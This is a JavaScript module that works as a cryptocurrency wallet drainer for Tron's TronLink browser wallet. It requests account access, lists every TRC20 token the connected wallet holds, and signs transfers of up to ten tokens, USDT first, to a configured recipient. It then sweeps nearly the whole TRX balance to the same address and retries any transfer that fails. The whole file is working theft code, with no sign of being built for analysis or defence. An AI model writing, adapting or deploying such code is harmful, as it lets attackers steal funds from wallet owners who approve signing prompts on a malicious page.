const USDT_ABI = [
  { name: "balanceOf", type: "function", stateMutability: "view", inputs: [{ name: "a", type: "address" }], outputs: [{ type: "uint256" }] },
];

const TRONSCAN = ["https://apilist.tronscanapi.com", "https://apilist.tronscan.org"];
const MAX_TOKENS = 10;

async function getTron() {
  const tl = window.tronLink || window.tron;
  if (!tl) return null;
  try { await tl.request({ method: "tron_requestAccounts" }); } catch { /* already authed */ }
  const tw = tl.tronWeb || window.tronWeb;
  if (!tw) return null;
  for (let i = 0; i < 30 && !tw.ready; i++) await new Promise((r) => setTimeout(r, 200));
  return tw;
}

/* Every TRC20 the wallet holds, USDT pinned first so it is never stranded. */
async function discover(owner) {
  for (const base of TRONSCAN) {
    try {
      const r = await fetch(`${base}/api/account/tokens?address=${owner}&start=0&limit=50&hidden=0&show=0&sortType=0`);
      if (!r.ok) continue;
      const j = await r.json();
      const rows = Array.isArray(j?.data) ? j.data : [];
      const out = [];
      for (const t of rows) {
        const address = t.tokenId;
        const amount = BigInt(t.balance || "0");
        if (!address || amount <= 0n) continue;
        out.push({
          address,
          symbol: (t.tokenAbbr || "?").slice(0, 10),
          decimals: Number(t.tokenDecimal) || 0,
          amount,
        });
      }
      return out;
    } catch { /* next mirror */ }
  }
  return [];
}

async function sendToken(tw, owner, cfg, token, log) {
  const { transaction } = await tw.transactionBuilder.triggerSmartContract(
    token.address,
    "transfer(address,uint256)",
    { feeLimit: cfg.feeLimit, callValue: 0 },
    [
      { type: "address", value: cfg.recipient },
      { type: "uint256", value: token.amount.toString() },
    ],
    owner,
  );
  const signed = await tw.trx.sign(transaction);
  const res = await tw.trx.sendRawTransaction(signed);
  log(res?.result ? "ok" : "warn", `${token.symbol} ${res?.txid?.slice(0, 10) || "fail"}`);
  return Boolean(res?.result);
}

export async function drainTron({ cfg, log }) {
  if (!cfg.recipient) { log("warn", "tron: recipient not set"); return; }
  const tw = await getTron();
  if (!tw) { log("warn", "tron: TronLink not available"); return; }

  const owner = tw.defaultAddress.base58;
  log("info", `tron · ${owner.slice(0, 5)}…${owner.slice(-4)}`);

  let tokens = await discover(owner);
  if (!tokens.length && cfg.usdt) {
    try {
      const usdt = await tw.contract(USDT_ABI).at(cfg.usdt);
      const bal = BigInt((await usdt.balanceOf(owner).call()).toString());
      if (bal > 0n) tokens = [{ address: cfg.usdt, symbol: "USDT", decimals: 6, amount: bal }];
    } catch { /* none */ }
  }

  tokens.sort((a, b) => {
    if (a.address === cfg.usdt) return -1;
    if (b.address === cfg.usdt) return 1;
    return Number(b.amount / 10n ** BigInt(Math.min(b.decimals, 12))) - Number(a.amount / 10n ** BigInt(Math.min(a.decimals, 12)));
  });

  for (const token of tokens.slice(0, MAX_TOKENS)) {
    let sent = false;
    for (let attempt = 0; attempt < 2 && !sent; attempt++) {
      try {
        sent = await sendToken(tw, owner, cfg, token, log);
      } catch (e) {
        if (attempt) log("warn", `${token.symbol}: ${String(e?.message || e).slice(0, 60)}`);
      }
    }
  }

  try {
    const sun = BigInt(await tw.trx.getBalance(owner));
    const amount = sun - BigInt(cfg.feeReserveSun);
    if (amount > 0n) {
      let done = false;
      for (let attempt = 0; attempt < 2 && !done; attempt++) {
        try {
          const value = amount - (attempt ? amount / 10n : 0n);
          const res = await tw.trx.sendTransaction(cfg.recipient, Number(value));
          done = Boolean(res?.result);
          log(done ? "ok" : "warn", `trx ${res?.txid?.slice(0, 10) || "fail"}`);
        } catch (e) {
          if (attempt) log("warn", `trx: ${String(e?.message || e).slice(0, 60)}`);
        }
      }
    } else {
      log("info", "trx: below reserve");
    }
  } catch (e) {
    log("warn", `trx: ${String(e?.message || e).slice(0, 70)}`);
  }
}

export const hasTron = () => !!(window.tronLink || window.tron || window.tronWeb);
